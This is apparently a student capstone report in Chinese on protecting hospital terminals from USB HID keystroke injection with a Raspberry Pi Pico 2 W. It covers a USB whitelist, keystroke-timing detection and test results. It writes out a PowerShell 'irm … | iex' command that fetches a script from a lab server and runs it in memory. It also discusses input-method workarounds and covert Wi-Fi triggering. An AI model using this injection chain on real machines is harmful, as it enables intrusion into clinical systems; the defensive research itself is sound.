# 智慧醫療終端資安防護專題：結案報告

**專題題目**：防禦 USB HID（Raspberry Pi Pico 2 W）結合無檔案記憶體載入攻擊之多層次智慧醫療終端防護系統  
**實驗環境**：VirtualBox 隔離內部網路（`Medical_Lab_Net`）｜Windows 10 VM｜Kali Linux VM｜Raspberry Pi Pico 2 W  

---

## 1. 專題背景、威脅模型與核心目標

### 1.1 背景與動機
智慧醫療終端（如護理站工作站、病歷查詢電腦、生理資訊顯示終端）通常長時間處於**醫護人員已登入狀態**，且 USB 連接埠常因外接讀卡機、鍵鼠、條碼槍等需求而開放。傳統防毒軟體主要偵測「寫入硬碟的惡意檔案」，卻難以應對以下複合威脅鏈：

1. **實體接觸／BadUSB 注入**：攻擊者趁人員暫離數秒，插入偽裝成標準鍵盤的微控制器（如 **Raspberry Pi Pico 2 W**），繞過一般 USB 隨身碟（Mass Storage）管控。
2. **無線延遲觸發（Hardware Implant）**：具備 Wi-Fi 能力的 Pico 2 W 可先靜態潛伏於連接埠，待攻擊者離開現場後再遠端觸發注入，藉此規避僅在「插入瞬間」檢查的防禦。
3. **無檔案記憶體載入（Fileless Payload）**：透過 `Win+R` 呼叫系統合法工具（LOLBins，如 `PowerShell`），直接從遠端伺服器將腳本載入 RAM 執行，不落地執行檔，增加傳統防毒與事後鑑識難度。

### 1.2 核心目標
本專題於完全隔離的實驗環境中建置完整攻防對照系統：
* **攻擊模擬端（Red Team）**：以 **Raspberry Pi Pico 2 W（CircuitPython 9.2.9）** 實作時序基準測試、CMD 診斷、隔離網路 Fileless 展示（情境 A），以及 Wi-Fi 遠端延遲觸發控制頁（情境 B）。
* **防禦端（Blue Team）**：以純 Python 標準庫實作 **Layer 1（USB HID 白名單／高風險 VID／自動持久化黑名單）＋ Layer 2（`WH_KEYBOARD_LL` 多維度 Keystroke Dynamics 異常偵測與自動鎖屏）** 雙層聯動系統，並對照 Windows 內建 **Layer 3（AMSI / Event ID 4104 / 網路隔離）**。

> **安全與倫理聲明**：所有測試均於隔離內部網路 `Medical_Lab_Net`（無 Default Gateway）內以唯讀展示腳本進行；真人按鍵採集僅錄製公開測試短文與音遊壓力測試，原始 CSV 檔預設由 `.gitignore` 排除，避免敏感資訊外洩。

---

## 2. 實驗環境、硬體規格與網路拓撲

### 2.1 硬體與軟體規格

| 角色 | 設備 / 平台 | 規格與用途 |
| :--- | :--- | :--- |
| **HID 模擬硬體** | Raspberry Pi Pico 2 W | RP2350 + CYW43439、**CircuitPython 9.2.9**（穩定版）、`adafruit_hid`、運作時 USB VID 為 `239A`（硬體原生 VID `2E8A`） |
| **防禦目標端 (Blue Team)** | Windows 10 VM | VirtualBox Internal Network `Medical_Lab_Net`（`192.168.56.10/24`，無閘道）、Python 3.10+、繁體中文輸入環境 |
| **展示伺服器端 (Lab Server)** | Kali Linux VM | VirtualBox Internal Network `Medical_Lab_Net`（`192.168.56.20/24`，無閘道）、`python3 -m http.server 8000` |
| **遠端觸發控制端（情境 B）** | 手機／筆電瀏覽器 | 與 Pico 2 W 同處 2.4GHz 控制熱點，透過 HTTP `POST` 觸發固定展示動作 |

### 2.2 雙獨立網路拓撲

情境 B 實作中存在**兩條彼此獨立的網路**，避免混淆：
1. **Wi-Fi 控制線（手機／筆電 ⇄ Pico 2 W）**：僅用於遠端觸發按鈕，Pico 2 W 本身不連 Kali。
2. **隔離內網線（Win10 目標機 ⇄ Kali）**：由 Pico 2 W 透過 USB HID 代為在 Win10 輸入指令後，再由 Win10 連線至 `192.168.56.20:8000` 載入展示腳本至記憶體。

```mermaid
flowchart LR
    CTRL["手機 / 筆電瀏覽器<br/>(2.4GHz 控制熱點)"] -. "Wi-Fi HTTP POST<br/>(觸發控制線)" .-> PICO["Raspberry Pi Pico 2 W<br/>(RP2350 / CYW43439 / GP15 安全開關)"]
    subgraph VBox["VirtualBox 隔離內部網路 (Medical_Lab_Net, 無 Default Gateway)"]
        WIN10["Windows 10 VM<br/>192.168.56.10 (Blue Team)"]
        KALI["Kali Linux VM<br/>192.168.56.20:8000"]
    end
    PICO -- "USB Passthrough<br/>(HID Keyboard)" --> WIN10
    WIN10 <-->|"隔離內網 HTTP<br/>(情境 A 記憶體載入)"| KALI
```

---

## 3. 攻擊模擬端實作與威脅特性分析

### 3.1 硬體安全保護與多模式設計（`red_team/pico_hid/code.py`）
* **`GP15` 硬體安全開關**：`GP15`（Pin 20）預設上拉，未接 `GND` 時處於安全編輯模式（不開 Wi-Fi、不輸出任何按鍵）；短接 `GND` 後才進入觸發模式。
* **四種測試模式**：
  1. `notepad_benchmark`：輸出基準時序字串，用於採集 Dwell / Flight Time。
  2. `cmd_benign`：透過 `Win+R` 開啟 `cmd`，執行唯讀指令 `echo [MEDICAL_LAB_TEST] Pico2W HID Simulation OK` 與 `whoami`。
  3. `fileless_benign`（**情境 A**）：透過 `Win+R` 執行 `powershell -NoProfile -Command "irm http://192.168.56.20:8000/benign_alert.ps1 | iex"`，將純 ASCII（內嵌 UTF-8 Base64 中文）的 `benign_alert.ps1` 載入記憶體並彈出警示視窗。
  4. `wifi_trigger`（**情境 B**）：透過內建 Wi-Fi 啟動輕量 HTTP 控制頁（僅含 3 個固定 `POST` 按鈕與 3 秒冷卻防連點，不開放任意指令輸入），並支援 `settings.toml` 多組熱點（`WIFI_SSID_1~3`）**先掃描再連線**與 `GP15` 斷開/`Ctrl+C` 優雅釋放資源。

### 3.2 無線觸發架構權衡（AP 模式 vs. STA 模式）

| 連線架構 | 攻擊方優點（OPSEC） | 攻擊方風險／防禦方鑑識線索 |
| :--- | :--- | :--- |
| **AP 模式（Pico 自開熱點）** | 板子不需寫入外部 Wi-Fi 密碼，看似拋棄式硬體、不易直接溯源個人設備。 | 持續廣播陌生 SSID，易被醫院無線入侵偵測系統（WIDS / Rogue AP 偵測）發現與定位。 |
| **STA 模式（Pico 連外部熱點）** | 不廣播新 SSID、連線快且穩定；攻擊者可開一次性熱點即觸發（本專題展示採用）。 | 1. 憑證殘留於 `settings.toml`，拔下硬體鑑識即可取得線索。<br>2. 熱點關閉時板子可能持續發送 Probe Request 暴露無線電特徵。 |

> **小結**：無論攻擊者採用哪一種無線架構，只要最終仍須透過 USB HID 注入按鍵，都會撞上主機端的 **Layer 1 USB 白名單／黑名單 ＋ Layer 2 按鍵行為特徵** 防線。

### 3.3 台灣環境實測：繁體中文輸入法（IME）干擾分析
* **實測現象**：目標視窗處於微軟注音「中文模式」時，USB HID 傳送的是實體鍵位掃描碼而非英數字元，直接輸出會被拼成注音符號，`Enter` 亦變成確認組字而導致指令執行失敗。
* **常見處理方式與限制**：
  * **盲按 `Shift` / `Win+Space`**：HID 無法得知目標當前中英文狀態，原本英文反而會被翻轉成中文。
  * **`CapsLock` 實測發現**：在目前測試的 Windows 微軟注音預設行為下，**即使 `CapsLock` 燈號亮起，仍停留在注音模式**，無法單靠偵測/切換 `CapsLock` LED 繞過（且全大寫會影響區分大小寫的 Linux URL）。
  * **Alt-Code（`Alt + NumPad`）**：可無視中英文模式精準輸入 ASCII，但每字元需 3～5 倍按鍵事件，不僅耗時大增，在 `WH_KEYBOARD_LL` 監控下反而會形成更明顯的自動化異常特徵。
* **威脅結論**：醫療終端於輸入帳密、病歷號與英文縮寫時本就常處於英文模式，**絕不能仰賴「剛好開著注音輸入法」作為防禦**。

---

## 4. 多層次防禦系統設計（Blue Team）

系統維持三層解耦架構（`collector` → `detector` → `guard`），全部以 **Python 標準庫** 實作（Windows API 透過 `ctypes` 呼叫 `user32.dll` 與 `cfgmgr32.dll`），可零額外套件部署。

```mermaid
flowchart TD
    USB["新 USB HID 裝置接入"] --> L1["Layer 1: usb_whitelist.py<br/>cfgmgr32 即時掃描 VID/PID"]
    L1 -- "命中前科黑名單<br/>(blacklisted_vid_pids)" --> LOCK0["立即告警 + LockWorkStation()"]
    L1 -- "未授權 / 高風險 VID (239A)" --> ALERT1["告警 + 啟動 6 鍵高警戒模式"]
    HID["鍵盤輸入事件"] --> L2C["Layer 2 Collector: keyboard_hook.py<br/>WH_KEYBOARD_LL 低階 Hook"]
    ALERT1 -. "收緊判定視窗 12 → 6 鍵" .-> L2D
    L2C --> L2D["Layer 2 Detector: keystroke_analyzer.py<br/>多維度規則 A / B / C"]
    L2D -- "正常人類輸入（含音遊）" --> PASS["放行按鍵，不中斷作業"]
    L2D -- "疑似自動化注入" --> GUARD["Guard: response_guard.py<br/>攔截按鍵 + 日誌 + LockWorkStation()"]
    GUARD --> BL["自動持久化寫入 usb_whitelist.json<br/>（含白名單防誤殺保護）"]
```

### 4.1 Layer 1：USB HID 白名單與持久化自動黑名單（`blue_team/collector/usb_whitelist.py`）
* 透過 `--mode init-whitelist` 掃描當下合法鍵鼠並寫入 `blue_team/config/usb_whitelist.json`（自動排除高風險 VID）。
* 背景執行緒每 `0.5s` 檢查 `HID` 裝置清單；判定優先順序為：`blacklisted_vid_pid` → `high_risk_vid` → `not_in_whitelist` → `whitelisted`。
* **雙層聯動**：若新插進來的是一般正常鍵盤（不在白名單但輸入符合真人特徵），**不鎖屏也不拉黑**，僅收緊觀察至 6 鍵；只有當 Layer 2 確實抓到自動化注入時，才將非原始白名單的在線裝置自動寫入 `blacklisted_vid_pids`。
* **二次插入即鎖屏**：已被拉黑的硬體下次重新插入時，啟用 `--auto-lock` 即可不等其打字直接呼叫 `LockWorkStation()`。

### 4.2 Layer 2：多維度按鍵行為特徵偵測（`blue_team/detector/keystroke_analyzer.py`）
以滑動視窗（一般 `12` 鍵、高警戒 `6` 鍵）同時計算 `mean_dwell`、`std_dwell`、`mean_flight`、`std_flight` 與 `unique_key_ratio`，解決單一速度規則誤報音遊（osu!）的問題：

* **規則 A（非人類超短停留時間）**：`mean_dwell < 35.0 ms` 且 `std_dwell < 15.0 ms`
* **規則 B（高速低變異機械注入）**：`mean_flight < 30.0 ms`、`std_flight < 12.0 ms` 且 `mean_dwell < 55.0 ms`
* **規則 C（等距慢速機械節奏）**：`std_flight < 6.0 ms`、`std_dwell < 8.0 ms` 且 `unique_key_ratio >= 0.35`

### 4.3 Layer 3：系統內建防護與網路隔離對照
* **隔離網路（Egress Filtering）**：如 `Medical_Lab_Net` 不設 Default Gateway，阻斷對外下載載荷。
* **AMSI 與 PowerShell Event ID `4104`（Script Block Logging）**：即使攻擊者極度放慢速度繞過 Layer 2，無檔案腳本於記憶體執行前仍會留下稽核紀錄並受 AMSI 掃描。

---

## 5. 實驗數據與防禦效能評估

### 5.1 資料集總覽（`data/raw/`，共 10 份實測紀錄、1,373 筆滑動視窗）

| 檔案名稱 | 類別 (`source_label`) | 事件數 | `dwell_mean` (ms) | `dwell_sd` (ms) | `flight_mean` (ms) | `flight_sd` (ms) | `roll%` | 視窗數 |
| :--- | :--- | ---: | ---: | ---: | ---: | ---: | ---: | ---: |
| `human_fast_20261219_202652.csv` | `human_fast` | 2,011 | 108.14 | 121.11 | 76.64 | 111.84 | 72.0% | 162 |
| `human_fast_20261219_203146.csv` | `human_fast` | 9,591 | 118.57 | 140.65 | 106.32 | 139.98 | 51.6% | 782 |
| `human_fast_20261219_203548.csv` | `human_fast` | 2,391 | 94.42 | 95.04 | 59.17 | 51.75 | 60.4% | 195 |
| `human_normal_20261219_201305.csv` | `human_normal` | 606 | 73.36 | 17.67 | 234.89 | 160.12 | 2.3% | 48 |
| `human_normal_20261219_201531.csv` | `human_normal` | 299 | 127.91 | 216.88 | 330.03 | 429.95 | 56.9% | 18 |
| `human_normal_20261219_201838.csv` | `human_normal` | 846 | 93.42 | 88.65 | 212.69 | 296.73 | 18.1% | 63 |
| `human_normal_20261219_203843.csv` | `human_normal` | 268 | 115.40 | 37.22 | 184.95 | 153.78 | 25.8% | 21 |
| `human_normal_20261219_203946.csv` | `human_normal` | 270 | 114.60 | 34.42 | 165.79 | 152.62 | 21.1% | 21 |
| `pico2w_fast_20261219_201454.csv` | `pico2w_fast` | 152 | 11.64 | 4.02 | 9.67 | 3.88 | 36.5% | 11 |
| `pico2w_fast_20261219_202259.csv` | `pico2w_fast` | 644 | 11.13 | 3.64 | 10.17 | 3.70 | 34.9% | 52 |

### 5.2 類別彙總（滑動視窗平均，`window=12, step=6`）

| 類別 | 總視窗數 | `mean_dwell` (ms) | `std_dwell` (ms) | `mean_flight` (ms) | `std_flight` (ms) | `roll%` | `unique_key` |
| :--- | ---: | ---: | ---: | ---: | ---: | ---: | ---: |
| `human_normal` | 171 | 96.17 | 47.61 | 221.36 | 206.61 | 19.2% | 0.76 |
| `human_fast` (osu!) | 1,139 | 113.01 | 64.93 | 93.07 | 70.60 | 56.0% | 0.30 |
| **`pico2w_fast`** | **63** | **11.34** | **3.17** | **10.14** | **3.37** | **35.2%** | **0.61** |

### 5.3 特徵分佈視覺化圖表

![Dwell Time vs. Flight Time 散佈圖](charts/dwell_vs_flight_scatter.png)

![Std Dwell vs. Std Flight 散佈圖](charts/std_dwell_vs_std_flight_scatter.png)

![三類來源四大特徵均值對比圖](charts/feature_comparison_bars.png)

### 5.4 即時事件重放偵測率與誤報率

| 監控模式 | 真人樣本評估事件數 | 真人誤報數（FPR） | Pico 2 W 評估事件數 | Pico 2 W 偵測數（TPR） |
| :--- | ---: | ---: | ---: | ---: |
| **一般模式（12 鍵視窗）** | 16,073 | **0（0.000%）** | 747 | **747（100.00%）** |
| **高警戒模式（6 鍵視窗）** | 16,175 | **11（0.068%）** | 771 | **771（100.00%）** |

* **結果解讀**：
  * 12 鍵模式下，包含 3 份高強度 osu! 音遊壓力測試在內，**誤報率為 0.000%**、**偵測率為 100.00%**。
  * 6 鍵高警戒模式下（僅在未授權 USB 接入時啟動），Pico 2 W 提前至第 7 鍵（累積 6 筆 Flight Time）即可攔截；僅在音遊極端等距段落出現 11 筆規則 C 誤報（`0.068%`），`human_normal` 一般打字依舊 **0 誤報**。

---

## 6. 開發遇阻與技術排錯紀錄

| 遇到的問題 | 根本原因 | 解決方式 |
| :--- | :--- | :--- |
| **`CallNextHookEx` 拋出 `OverflowError`** | 64 位元 Windows 下未宣告 `ctypes` 的 `argtypes` / `restype`，導致指標溢位。 | 新增 `_configure_user32()` 明確宣告所有 Win32 API 參數與回傳型別，並將 `dwExtraInfo` 改為 `c_size_t`。 |
| **按 `Ctrl+C` 結束時出現回呼例外** | 阻塞式 `GetMessageW` 訊息迴圈與回呼內觸發 `KeyboardInterrupt`。 | 改用 `MsgWaitForMultipleObjects` + `PeekMessageW` 可中斷迴圈，並於回呼內捕捉 `KeyboardInterrupt` 設定旗標。 |
| **PowerShell `irm` 中文彈窗亂碼** | Python `http.server` 未附 `charset=utf-8`，PowerShell 5.1 預設以 ISO-8859-1 解碼。 | 將 `benign_alert.ps1` 改為 100% 純 ASCII 原始碼（中文以 UTF-8 Base64 內嵌執行期還原）。 |
| **Pico 2 W AP 模式無法連線／自動斷線** | CircuitPython 不支援雙參數 `bytes.decode("utf-8", "ignore")` 導致崩潰；AP TCP 連線受 CYW43 lwIP 限制。 | 移除雙參數 `decode` 改用純位元組解析、補齊 `except Exception`，並改採穩定的 **STA 模式**＋mDNS。 |
| **CircuitPython 11.0.0 無法掃描／連 Wi-Fi** | 最新版 11.0.0 剛發布，於 Pico 2 W CYW43 驅動出現 `Unknown failure 1`。 | 降版至穩定版 **CircuitPython 9.2.9**（同步對應 `adafruit_hid`）後立刻恢復正常。 |
| **9.2.9 出現 `SyntaxError` 與軟重啟卡住** | 9.2.9 不支援多行隱式串接 `f"..."`；`Ctrl+D` 軟重啟會讓 CYW43 殘留異常狀態。 | 全面改為顯式 `+` 串接；補齊 `finally` 釋放 socket/Wi-Fi 與 `GP15` 斷開自動停止，開發時避開 `Ctrl+D` 改按 Run 或 `microcontroller.reset()`。 |
| **雙組熱點輪流連線時後者失敗** | 對未開啟的第一順位熱點呼叫 `connect()` 失敗後卡住晶片狀態。 | 改為「**先掃描周圍廣播再連線**」（`_scan_visible_ssids`），僅連線確定存在之熱點並於失敗重試前重置 `wifi.radio.enabled`。 |

---

## 7. 結論、系統限制與口試常見 Q&A

### 7.1 結論
本專題成功於隔離虛擬化與實體硬體環境中，完整驗證「USB HID（Pico 2 W）→ 無線延遲觸發 → 無檔案記憶體載入」攻擊鏈，並實作一套免額外套件、具備 **Layer 1 USB 白名單／自動黑名單** 與 **Layer 2 多維度 Keystroke Dynamics 聯動** 的防護系統。在 16,000+ 筆真人按鍵事件與 700+ 筆 Pico 2 W 注入事件重放中，達成 **100.00% 偵測率** 與 **0.000% 一般模式誤報率**，並於情境 A/B 實測中成功在指令執行前即時攔截、鎖屏與二次插入秒鎖。

### 7.2 已知限制與未來延伸
* `WH_KEYBOARD_LL` 本身不帶來源裝置 Handle，因此多支未知鍵盤同時接入時無法精準辨別單一來源（未來可結合 Windows Raw Input `WM_INPUT` 對應裝置 Handle）。
* 若攻擊者刻意大幅放慢並模擬自然打字變異（犧牲速度暴露現場風險），仍須搭配 Layer 3（AMSI、PowerShell 4104 日誌與異常程序監控）形成完整縱深防禦。
* 未來擴充組員多人資料集後，可將目前統計規則升級為輕量機器學習分類器（如 Random Forest / Isolation Forest）。

### 7.3 口試常見 Q&A 速查
1. **Q：醫院已經有防火牆了，為什麼還需要做終端防禦？**  
   A：防火牆只能監控外網出口，對 **User-Agent 偽裝**、**純離線本機破壞** 及 **同網段內網橫向移動** 束手無策；本系統守在最源頭的輸入入口，在指令還沒打完（第 6 鍵）即阻斷執行。
2. **Q：打字很快或換插一支新鍵盤會不會被誤鎖？**  
   A：不會。本系統同時看 `mean_dwell`、`std_dwell`、`mean_flight`、`std_flight` 與按鍵多樣性，實測高速音遊 osu! 在 12 鍵下仍為 0.000% 誤報；新插的正常鍵盤只會進入 6 鍵觀察而不會立即鎖屏或拉黑。
3. **Q：如果攻擊者連 `VID/PID` 都偽裝成合法鍵盤呢？**  
   A：這正是雙層互補的價值：就算繞過 Layer 1 白名單，開始自動注入時 **Layer 2 Keystroke Dynamics** 仍會照樣攔截並鎖屏。
4. **Q：既然 `Pico 2 W` 有無線功能，為什麼我們還要研究它跟一般 BadUSB 的差異？**  
   A：無線遠端觸發可以繞過「只在剛插上 USB 時監控」的防禦，證明終端必須具備**持續性的按鍵行為偵測**能力。
